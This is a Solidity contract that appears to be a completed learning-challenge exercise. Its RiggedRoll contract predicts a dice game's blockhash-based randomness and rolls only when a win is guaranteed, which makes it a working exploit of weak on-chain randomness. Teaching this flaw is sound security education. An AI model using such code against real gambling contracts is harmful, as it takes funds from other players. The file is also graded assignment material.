pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    DiceGame public diceGame;

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    // Implement the `withdraw` function to transfer Ether from the rigged contract to a specified address.
    function withdraw(address _addr, uint256 _amount) external onlyOwner {
        require(address(this).balance >= _amount, "Insufficient balance");
        (bool sent, ) = _addr.call{value: _amount}("");
        require(sent, "Failed to send Ether");
    }

    // Create the `riggedRoll()` function to predict the randomness in the DiceGame contract and only initiate a roll when it guarantees a win.
    function riggedRoll() external {
        require(address(this).balance >= 0.002 ether, "Insufficient balance");

        // Get the current nonce from DiceGame contract
        uint256 currentNonce = diceGame.nonce();

        // Predict the randomness using the exact same method as DiceGame
        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), currentNonce));
        uint256 predictedRoll = uint256(hash) % 16;

        console.log("\t", "   Rigged Roll Prediction:", predictedRoll);

        // Only roll if it's a winning roll (0-5)
        require(predictedRoll <= 5, "Not a winning roll");

        // Call rollTheDice() with 0.002 ether
        diceGame.rollTheDice{value: 0.002 ether}();
    }

    // Include the `receive()` function to enable the contract to receive incoming Ether.
    receive() external payable {}
}
